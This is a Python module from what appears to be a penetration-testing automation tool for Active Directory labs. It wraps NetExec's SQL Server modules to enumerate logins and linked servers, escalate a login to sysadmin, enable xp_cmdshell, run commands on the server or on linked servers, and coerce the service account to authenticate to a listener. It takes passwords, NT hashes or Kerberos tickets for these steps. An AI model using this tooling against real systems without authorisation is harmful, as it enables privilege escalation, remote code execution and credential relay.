"""Typed wrapper around NetExec's `mssql` protocol modules: SQL Server logins, links, privileges,
xp_cmdshell, and commands on the server or on a linked one.

Why this exists: Microsoft SQL Server in an Active Directory lab is a road to code execution and to
other servers. A login can impersonate a sysadmin, own a database it can make execute for it, be
sysadmin already, or reach a linked server that trusts it. The Hacker Recipes keeps only a stub on
MSSQL locally, so everything here was read off the installed NetExec's own modules (nxc 1.5.1,
/opt/nxc/lib/python3.13/site-packages/nxc/modules/ and protocols/mssql.py, read 2026-12-10), not
from a recipe and not from memory.

OPERATIONS (the allowlist; the caller picks one, never a flag):
  logins        -M enum_logins              every login of the instance: name, type, status     READ
  links         -M enum_links               the linked servers and which login each uses        READ
  priv          -M mssql_priv               what the login is and where sysadmin is from        READ
  privesc       -M mssql_priv ACTION=privesc   make the login a sysadmin (impersonation or
                                              a owned database's stored procedure)             WRITE
  rollback      -M mssql_priv ACTION=rollback take that role back off                        WRITE
  enable_cmdshell   -M enable_cmdshell ACTION=enable   xp_cmdshell on the instance           WRITE
  disable_cmdshell  -M enable_cmdshell ACTION=disable  and off again                       WRITE
  exec          -x COMMAND                  one command on the server (needs sysadmin)         EXEC
  link_enable_cmdshell  -M link_enable_cmdshell ACTION=enable   LINKED_SERVER=<n>           WRITE
  link_disable_cmdshell -M link_enable_cmdshell ACTION=disable  LINKED_SERVER=<n>           WRITE
  link_exec     -M link_xpcmd LINKED_SERVER=<n> CMD=<command>   a command on a linked server EXEC
  coerce        -M mssql_coerce -o LISTENER=<ip>   make the server's service account authenticate
                                              toward a listener of ours (36 file-path statements) COERCE

A command goes into the tool as one option value (`-x` takes it whole; the link modules embed it in
a query string between doubled quotes). It may hold letters, digits, spaces and `./\\:-_%@(){}"'=,;|&<>`
-- enough for a shell command, and no backticks or newlines.

HYGIENE: no secret is recovered here. The login (password, NT hash, AES key, or a Kerberos ticket)
is revealed from the depot at run time, placed only in the argv the runner execs (no shell), and
starred in every masked or logged command. What a command printed is the target's text: it rides the
job back for the plan's artifact and a bounded sample on the result, as remote_exec's does, and
never reaches the evidence log.

INTERFACES VERIFIED off the installed NetExec (see the source lines named above). Every console
line is "<module-or-MSSQL> <host> <port> <name> <message>"; the parsers peel that prefix off and
match the module's own lines:
  enum_logins            "Enumerated logins", a header, then "<name padded to 35> <type padded to
                         15> <status>" per login; "No logins found."
  enum_links             "Linked servers found:" then "Linked server: <s>", "  - Local login: <l>",
                         "  - Remote login: <r>"; "No linked servers found."
  mssql_priv             "<u> is sysadmin" | "<u> can privesc via dbowner" | "<u> can impersonate:
                         <g> (sysadmin)" | "(which can privesc via dbowner)" | "<u> can impersonate:
                         <g>" | "<u> is already a sysadmin" | "can't find any path to privesc" |
                         "<u> is now a sysadmin! (<label>)" | "sysadmin role removed" | "failed to
                         remove sysadmin role" | "<u> is not sysadmin"
  enable_cmdshell        "xp_cmdshell successfully enabled." | "... disabled." | "Failed to
                         <enable|disable> xp_cmdshell: <error>"
  -x                     "Executed command via mssqlexec" then one line per line of output;
                         "Execute command failed, error: <e>" | "No command to execute specified!"
  link_enable_cmdshell   "xp_cmdshell enabled on <s>" | "xp_cmdshell disabled on <s>"
  link_xpcmd             "Executed command via linked server" then the output lines | "Command
                         executed but returned no output" | "No result returned from query"
  mssql_coerce           "Commands executed successfully, check the listener for results" | one
                         "[-] Failed to execute command: <statement>, Error: <e>" per statement the
                         server refused | "[-] LISTENER option is required!"
  flags                  --port PORT (1433); -d DOMAIN or --local-auth; -k --use-kcache;
                         --aesKey; --kdcHost; -x COMMAND; -M; -o.
None of these has been compared with a real SQL Server's output.
"""

from __future__ import annotations

import ipaddress
import re
from enum import Enum

from pydantic import BaseModel, ConfigDict, field_validator, model_validator

from .ticketlogin import TicketLogin

from ..policy.scope import ActionClass

MAX_ROWS = 2000      # logins or links kept
OUTPUT_SAMPLE = 4000  # characters of a command's output shown on the result

_SAFE_ARG = re.compile(r"^[A-Za-z0-9_.,:/@=-]+$")   # structural args only; never the secret
_CONTROL = re.compile(r"[\x00-\x1f\x7f]")
_HEX = re.compile(r"^[0-9a-fA-F]+$")
_FQDN = re.compile(
    r"^(?=.{1,253}$)[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?"
    r"(\.[A-Za-z0-9_]([A-Za-z0-9_-]{0,61}[A-Za-z0-9_])?)*$"
)
_HOST = re.compile(r"^[A-Za-z0-9_.-]{1,253}$")
_USERNAME = re.compile(r"^[^-@\s\\/:*?\"<>|\x00-\x1f][^@\s\\/:*?\"<>|\x00-\x1f]{0,255}(@[A-Za-z0-9_.-]{1,253})?$")
_LOOT_ID = re.compile(r"^[A-Za-z0-9_-]{1,64}$")
# a linked server's name, as it is registered in the instance
_LINK = re.compile(r"^[A-Za-z0-9_.$ ]{1,128}$")
# one shell command: no backticks, no newlines, no control characters
_COMMAND = re.compile(r"^[A-Za-z0-9 _./\\:%@(){}\"'=,;|&<>*?+\[\]-]{1,1000}$")
_BLANK_LM = "aad3b435b51404eeaad3b435b51404ee"
_STARS = "********"


class Operation(str, Enum):
    logins = "logins"                    # every login of the instance
    links = "links"                      # the linked servers
    priv = "priv"                        # what the login is, and where sysadmin is from
    privesc = "privesc"                  # make the login a sysadmin (a write on the server)
    rollback = "rollback"                # take the sysadmin role back off
    enable_cmdshell = "enable_cmdshell"  # xp_cmdshell on the instance (a write)
    disable_cmdshell = "disable_cmdshell"
    exec = "exec"                        # one command on the server (needs sysadmin)
    link_enable_cmdshell = "link_enable_cmdshell"   # xp_cmdshell on a linked server (a write)
    link_disable_cmdshell = "link_disable_cmdshell"
    link_exec = "link_exec"              # one command on a linked server
    coerce = "coerce"                    # the service account made to authenticate to a listener


READS = (Operation.logins, Operation.links, Operation.priv)
LINKED = (Operation.link_enable_cmdshell, Operation.link_disable_cmdshell, Operation.link_exec)
RUNS = (Operation.exec, Operation.link_exec)
COERCES = (Operation.coerce,)
# the two statements of mssql_coerce that need no privilege on the instance (the first two it sends)
OPEN_METHODS = ("xp_dirtree", "xp_fileexist")


class MssqlRequest(TicketLogin):
    """A runnable `nxc mssql` call: the SQL Server host, the login (exactly one secret), the
    operation and its one or two parameters. A command is one value; it never reaches a shell on
    the runner."""

    model_config = ConfigDict(extra="forbid")

    operation: Operation
    host: str                  # the SQL Server's address: the plan's policy target
    username: str
    port: int = 1433
    domain: str | None = None   # -d: the domain of a Windows login
    local_auth: bool = False    # --local-auth: a login local to the SQL Server
    kdc_host: str | None = None  # --kdcHost, for a Kerberos login
    linked_server: str | None = None  # the linked operations
    command: str | None = None        # exec / link_exec
    listener_ip: str | None = None    # coerce: where the server is made to authenticate
    # exactly one secret (the login)
    password: str | None = None
    nt_hash: str | None = None
    lm_hash: str | None = None
    aes_key: str | None = None
    use_ccache: bool = False

    @field_validator("host")
    @classmethod
    def _host(cls, value: str) -> str:
        # an address: the runner's policy check and the egress lock work on addresses, and the
        # runner has no name resolution to rely on
        return str(ipaddress.ip_address(value.strip()))

    @field_validator("username")
    @classmethod
    def _username(cls, value: str) -> str:
        value = value.strip()
        if not _USERNAME.match(value):
            raise ValueError("username: sAMAccountName or user@domain, no spaces or control characters")
        return value

    @field_validator("port")
    @classmethod
    def _port(cls, value: int) -> int:
        if not 1 <= value <= 65535:
            raise ValueError("port: 1 to 65535 (SQL Server's default is 1433)")
        return value

    @field_validator("domain")
    @classmethod
    def _domain(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".").lower()
        if not _FQDN.match(value):
            raise ValueError("domain: a fully qualified AD domain or a NetBIOS name")
        return value

    @field_validator("kdc_host")
    @classmethod
    def _kdc(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().rstrip(".")
        if not _FQDN.match(value):
            raise ValueError("kdc_host: the KDC's FQDN")
        return value

    @field_validator("linked_server")
    @classmethod
    def _linked(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not _LINK.match(value) or _CONTROL.search(value):
            raise ValueError("linked_server: the name the instance registers the linked server under")
        return value

    @field_validator("command")
    @classmethod
    def _command(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        if not value or not _COMMAND.match(value):
            raise ValueError("command: one shell command (no backticks, no newlines, at most 1000 characters)")
        return value

    @field_validator("listener_ip")
    @classmethod
    def _listener(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip()
        try:
            ipaddress.ip_address(value)
        except ValueError:
            raise ValueError("listener_ip: a bare IP address (the listener the server is made to talk to)")
        return value

    @field_validator("password")
    @classmethod
    def _password(cls, value: str | None) -> str | None:
        if value is None:
            return None
        if not value or _CONTROL.search(value):
            raise ValueError("password must not be empty or contain control characters")
        return value

    @field_validator("nt_hash", "lm_hash")
    @classmethod
    def _nt(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) != 32 or not _HEX.match(value):
            raise ValueError("hash must be 32 hex characters (one half of an LM:NT pair)")
        return value

    @field_validator("aes_key")
    @classmethod
    def _aes(cls, value: str | None) -> str | None:
        if value is None:
            return None
        value = value.strip().lower()
        if len(value) not in (32, 64) or not _HEX.match(value):
            raise ValueError("aes_key must be 32 (AES-128) or 64 (AES-256) hex characters")
        return value

    @model_validator(mode="after")
    def _coherent(self) -> MssqlRequest:
        if sum([self.password is not None, self.nt_hash is not None, self.aes_key is not None,
                self.use_ccache]) != 1:
            raise ValueError("give exactly one of: password, nt_hash, aes_key, use_ccache (Kerberos ccache)")
        if self.lm_hash is not None and self.nt_hash is None:
            raise ValueError("lm_hash only pairs with nt_hash")
        if self.domain and self.local_auth:
            raise ValueError("a login is either of a domain (domain) or local to the server (local_auth)")
        if self.operation in LINKED and not self.linked_server:
            raise ValueError(f"{self.operation.value} needs linked_server (the links operation lists them)")
        if self.operation not in LINKED and self.linked_server:
            raise ValueError("linked_server only applies to the linked operations")
        if self.operation in RUNS and not self.command:
            raise ValueError(f"{self.operation.value} needs command")
        if self.operation not in RUNS and self.command:
            raise ValueError("command only applies to exec and link_exec")
        if self.operation in COERCES and not self.listener_ip:
            raise ValueError("coerce needs listener_ip (where the server is made to authenticate)")
        if self.operation not in COERCES and self.listener_ip:
            raise ValueError("listener_ip only applies to coerce")
        return self

    def action_class(self) -> ActionClass:
        if self.operation in READS:
            return ActionClass.auth_traverse
        return ActionClass.intrusive   # code execution on the server, a write on it, or a coercion

    def _hashes(self) -> str:
        return f"{self.lm_hash or _BLANK_LM}:{self.nt_hash}"


class MssqlSpec(BaseModel):
    """The persistable part: everything but the secret. Names a depot credential (or a ticket with
    ticket_id); the engine reveals it at run time and calls to_request()."""

    model_config = ConfigDict(extra="forbid")

    operation: Operation
    host: str
    username: str
    credential_id: str              # a depot item: password, NT hash or AES key
    port: int = 1433
    domain: str | None = None
    local_auth: bool = False
    kdc_host: str | None = None
    linked_server: str | None = None
    command: str | None = None
    listener_ip: str | None = None

    _host = field_validator("host")(MssqlRequest._host.__func__)
    _username = field_validator("username")(MssqlRequest._username.__func__)
    _port = field_validator("port")(MssqlRequest._port.__func__)
    _domain = field_validator("domain")(MssqlRequest._domain.__func__)
    _kdc = field_validator("kdc_host")(MssqlRequest._kdc.__func__)
    _linked = field_validator("linked_server")(MssqlRequest._linked.__func__)
    _command = field_validator("command")(MssqlRequest._command.__func__)
    _listener = field_validator("listener_ip")(MssqlRequest._listener.__func__)

    @field_validator("credential_id")
    @classmethod
    def _credential(cls, value: str) -> str:
        value = value.strip()
        if not _LOOT_ID.match(value):
            raise ValueError("credential_id must be a depot loot id")
        return value

    def action_class(self) -> ActionClass:
        """The class of the operation, judged by the request's own rule (a stand-in secret)."""
        return self.to_request(password="stand-in").action_class()

    def to_request(self, **secret) -> MssqlRequest:
        return MssqlRequest(
            operation=self.operation, host=self.host, username=self.username, port=self.port,
            domain=self.domain, local_auth=self.local_auth, kdc_host=self.kdc_host,
            linked_server=self.linked_server, command=self.command, listener_ip=self.listener_ip,
            **secret,
        )


def build_argv(req: MssqlRequest, *, mask: bool = False) -> list[str]:
    """The exact argument vector for one `nxc mssql` run. mask=True stars the login secret. The
    runner execs this list (no shell). No recovered value is ever here (none is recovered)."""
    argv = ["nxc", "mssql", req.host, "-u", req.username, "--port", str(req.port)]
    if req.local_auth:
        argv += ["--local-auth"]
    elif req.domain:
        argv += ["-d", req.domain]
    if req.password is not None:
        argv += ["-p", _STARS if mask else req.password]
    elif req.nt_hash is not None:
        argv += ["-H", _STARS if mask else req._hashes()]
    elif req.aes_key is not None:
        argv += ["--aesKey", _STARS if mask else req.aes_key]
    else:  # use_ccache
        argv += ["-k", "--use-kcache"]
    if req.kdc_host:
        argv += ["--kdcHost", req.kdc_host]
    op = req.operation
    if op is Operation.exec:
        argv += ["-x", req.command]  # type: ignore[arg-type]
    elif op is Operation.logins:
        argv += ["-M", "enum_logins"]
    elif op is Operation.links:
        argv += ["-M", "enum_links"]
    elif op in (Operation.priv, Operation.privesc, Operation.rollback):
        argv += ["-M", "mssql_priv"]
        if op is not Operation.priv:
            argv += ["-o", f"ACTION={op.value}"]
    elif op in (Operation.enable_cmdshell, Operation.disable_cmdshell):
        action = "enable" if op is Operation.enable_cmdshell else "disable"
        argv += ["-M", "enable_cmdshell", "-o", f"ACTION={action}"]
    elif op in (Operation.link_enable_cmdshell, Operation.link_disable_cmdshell):
        action = "enable" if op is Operation.link_enable_cmdshell else "disable"
        argv += ["-M", "link_enable_cmdshell", "-o", f"LINKED_SERVER={req.linked_server}",
                 f"ACTION={action}"]
    elif op is Operation.link_exec:
        argv += ["-M", "link_xpcmd", "-o", f"LINKED_SERVER={req.linked_server}", f"CMD={req.command}"]
    else:  # coerce
        argv += ["-M", "mssql_coerce", "-o", f"LISTENER={req.listener_ip}"]
    # Guard structural args. The secret, the masked star, the login and the option values (each
    # validated by its own validator) are exempt: they are passed to exec as single elements.
    exempt = {req.password, req.aes_key, req._hashes() if req.nt_hash else None, _STARS,
              req.username, req.domain, req.kdc_host}
    exempt.add(req.command)
    exempt |= {arg for arg in argv if arg.startswith(("LINKED_SERVER=", "CMD="))}
    exempt.discard(None)  # type: ignore[arg-type]
    for arg in argv:
        if arg in exempt:
            continue
        if not _SAFE_ARG.match(arg):
            raise ValueError(f"refusing unsafe argument: {arg!r}")
    return argv


def render_command(req: MssqlRequest) -> str:
    """Command line for the operator to run by hand, with the login secret masked and the command
    shown as it is."""
    return " ".join(build_argv(req, mask=True))


# -- parsing -------------------------------------------------------------------------------------
# Every nxc console line is "<col1> <host> <port> <name> <message>"; peel that prefix, strip any
# ANSI, then match the module's own lines against the remaining message.
_LINE = re.compile(r"^\s*\S+\s+\S+\s+\d+\s+\S+\s+(?P<msg>.+?)\s*$")
_ANSI = re.compile(r"\x1b\[[0-9;]*m")
_LOGIN_HEADER = re.compile(r"^-{3,}\s+-{3,}\s+-{3,}$")
_LOGINS_NONE = re.compile(r"^No logins found")
_LINK_SERVER = re.compile(r"^Linked server:\s*(?P<server>.+?)\s*$")
_LINK_OLD = re.compile(r"^-\s*(?P<server>\S.*)$")          # the older module: one "  - <server>" each
_LINK_LOCAL = re.compile(r"^-\s*Local login:\s*(?P<login>.*?)\s*$")
_LINK_REMOTE = re.compile(r"^-\s*Remote login:\s*(?P<login>.*?)\s*$")
_LINK_NONE = re.compile(r"^No linked servers found")
_PRIV_IS = re.compile(r"^(?P<who>.+?) is (?:already )?a? ?sysadmin")
_PRIV_NOW = re.compile(r"^(?P<who>.+?) is now a sysadmin!")
_PRIV_DBOWNER = re.compile(r"^(?P<who>.+?) can privesc via dbowner$")
_PRIV_IMPERSONATE = re.compile(
    r"^(?P<who>.+?) can impersonate: (?P<grantor>.+?)"
    r"(?: \((?P<how>sysadmin|which can privesc via dbowner)\))?$")
_PRIV_REMOVED = re.compile(r"^sysadmin role removed$")
_CMDSHELL = re.compile(r"^xp_cmdshell successfully (?P<state>enabled|disabled)\.$")
_LINK_CMDSHELL = re.compile(r"^xp_cmdshell (?P<state>enabled|disabled) on (?P<server>.+)$")
_EXEC_OK = re.compile(r"^Executed command via (?:mssqlexec|linked server)$")
_EXEC_NONE = re.compile(r"^Command executed but returned no output$")
_OUTPUT_CAP = 20000  # characters of a command's output kept for the artifact

# what a line that says the tool failed starts with
_FAILED = ("Failed to", "Execute command failed", "No result returned", "No command to execute",
           "Please ", "can't", "Error", "Invalid ACTION")


def _messages(stdout: str) -> list[str]:
    """The <message> of every nxc console line, ANSI stripped."""
    out = []
    for raw in stdout.splitlines():
        m = _LINE.match(_ANSI.sub("", raw).rstrip())
        if m:
            out.append(m.group("msg").strip())
    return out


_BULLET = re.compile(r"^\[[-+*!]\]\s*")   # NetExec's own bullets: [*] information, [-] failure


def _last_error(messages: list[str]) -> str:
    """The last line nxc printed that says it failed: one with NetExec's failure bullet, or one of
    the modules' own refusal lines."""
    for msg in reversed(messages):
        if msg.startswith("[-]"):
            return _BULLET.sub("", msg)[:400]
        text = _BULLET.sub("", msg)
        if text.startswith(_FAILED) or text.endswith(" is not sysadmin"):
            return text[:400]
    return ""


def parse_logins(stdout: str) -> dict:
    """Every login of the instance: name, type, status. Metadata only."""
    logins, found, none = [], False, False
    messages = _messages(stdout)
    for msg in messages:
        if msg == "Enumerated logins":
            found = True
        elif _LOGINS_NONE.match(msg):
            none = True
        elif not found or msg.startswith("Login Name") or _LOGIN_HEADER.match(msg) or msg.startswith("["):
            continue   # the header, and NetExec's own bullets after the rows
        else:
            cells = msg.split(None, 2)
            if len(cells) == 3 and len(logins) < MAX_ROWS:
                logins.append({"name": cells[0], "type": cells[1], "status": cells[2]})
    return {"logins": logins, "count": len(logins),
            "error": None if (found or none) else _last_error(messages)}


def parse_links(stdout: str) -> dict:
    """The linked servers, with the local and the remote login each one uses."""
    links: list[dict] = []
    messages = _messages(stdout)
    none = False
    for msg in messages:
        m = _LINK_SERVER.match(msg)
        if m:
            if len(links) < MAX_ROWS:
                links.append({"server": m.group("server"), "local_login": "", "remote_login": ""})
            continue
        if _LINK_NONE.match(msg):
            none = True
            continue
        if not links:
            # the older module printed only "  - <server>" under "Linked servers found:"
            old = _LINK_OLD.match(msg)
            if old and len(links) < MAX_ROWS:
                links.append({"server": old.group("server"), "local_login": "", "remote_login": ""})
            continue
        m = _LINK_LOCAL.match(msg)
        if m:
            links[-1]["local_login"] = m.group("login")
            continue
        m = _LINK_REMOTE.match(msg)
        if m:
            links[-1]["remote_login"] = m.group("login")
    return {"links": links, "count": len(links),
            "error": None if (links or none) else _last_error(messages)}


def parse_priv(stdout: str, operation: Operation) -> dict:
    """What the login is and where sysadmin is from; for privesc and rollback, whether it changed.
    Metadata only."""
    out: dict = {"sysadmin": False, "db_owner": False, "impersonations": [], "changed": False, "error": None}
    messages = _messages(stdout)
    for msg in messages:
        if _PRIV_IS.match(msg):
            out["sysadmin"] = True
        if _PRIV_NOW.match(msg):
            out["sysadmin"], out["changed"] = True, True
        elif _PRIV_DBOWNER.match(msg):
            out["db_owner"] = True
        elif (m := _PRIV_IMPERSONATE.match(msg)):
            out["impersonations"].append({
                "who": m.group("who"), "grantor": m.group("grantor"),
                "grantor_is": (m.group("how") or "").replace("which can privesc via ", "")})
        elif _PRIV_REMOVED.match(msg):
            out["changed"] = True
    if operation in (Operation.privesc, Operation.rollback) and not out["changed"]:
        out["error"] = _last_error(messages)
    elif operation is Operation.priv and not (out["sysadmin"] or out["db_owner"] or out["impersonations"]):
        out["error"] = _last_error(messages)   # a refused login prints nothing of the module's
    return out


def parse_cmdshell(stdout: str) -> dict:
    """Whether xp_cmdshell was switched, on the instance or on the linked server."""
    out: dict = {"changed": False, "state": "", "server": "", "error": None}
    messages = _messages(stdout)
    for msg in messages:
        m = _LINK_CMDSHELL.match(msg) or _CMDSHELL.match(msg)
        if m:
            out.update(changed=True, state=m.group("state"), server=m.groupdict().get("server", ""))
    if not out["changed"]:
        out["error"] = _last_error(messages)
    return out


def parse_exec(stdout: str) -> dict:
    """What a command printed. The output is the TARGET's text: it goes to the plan's artifact and
    a bounded sample comes back on the result, exactly as remote_exec's does."""
    out: dict = {"ran": False, "output": "", "error": None}
    messages = _messages(stdout)
    started, lines = False, []
    for msg in messages:
        if _EXEC_OK.match(msg):
            started = out["ran"] = True
        elif started:
            lines.append(msg)
        elif _EXEC_NONE.match(msg):
            out["ran"] = True
    out["output"] = "\n".join(lines)[:_OUTPUT_CAP]
    if not out["ran"]:
        out["error"] = _last_error(messages)
    return out


_COERCE_DONE = re.compile(r"^Commands executed successfully, check the listener for results$")
_COERCE_FAILED = re.compile(r"^Failed to execute command: (?P<statement>.+?), Error: ")
# the name of a refused statement: its first two words, and only word characters in them
_METHOD_WORD = re.compile(r"[A-Za-z_][A-Za-z0-9_\[\]#*]*")
MAX_FAILED = 40


def parse_coerce(stdout: str) -> dict:
    """What an mssql_coerce run said. The module sends its statements and reports only the ones the
    server refused, then one line that says it is done; what reached the listener is the listener's
    business (a relay session), not this run's. Metadata only: the statements are the module's own
    text, never the target's, and only their names are kept."""
    out: dict = {"sent": False, "listener": "", "failed": 0, "failed_methods": [], "error": None}
    messages = _messages(stdout)
    methods: list[str] = []
    for msg in messages:
        text = _BULLET.sub("", msg)
        if _COERCE_DONE.match(text):
            out["sent"] = True
        elif (m := _COERCE_FAILED.match(text)):
            out["failed"] += 1
            words = [(_METHOD_WORD.match(word).group() if _METHOD_WORD.match(word) else "")
                     for word in m.group("statement").split()[:2]]
            words = [w for w in words if w]
            if len(methods) < MAX_FAILED:
                methods.append(" ".join(words) or "unknown")
    out["failed_methods"] = methods
    if not out["sent"]:
        out["error"] = _last_error(messages)
    return out


def parse_mssql(req: MssqlRequest, stdout: str) -> dict:
    """What one run did, for the operation it was. Dispatch to the operation's parser."""
    op = req.operation
    if op is Operation.coerce:
        out = parse_coerce(stdout)
        out["listener"] = req.listener_ip or ""
    elif op is Operation.logins:
        out = parse_logins(stdout)
    elif op is Operation.links:
        out = parse_links(stdout)
    elif op in (Operation.priv, Operation.privesc, Operation.rollback):
        out = parse_priv(stdout, op)
    elif op in (Operation.enable_cmdshell, Operation.disable_cmdshell,
                Operation.link_enable_cmdshell, Operation.link_disable_cmdshell):
        out = parse_cmdshell(stdout)
    else:
        out = parse_exec(stdout)
    return {"operation": op.value, **out}
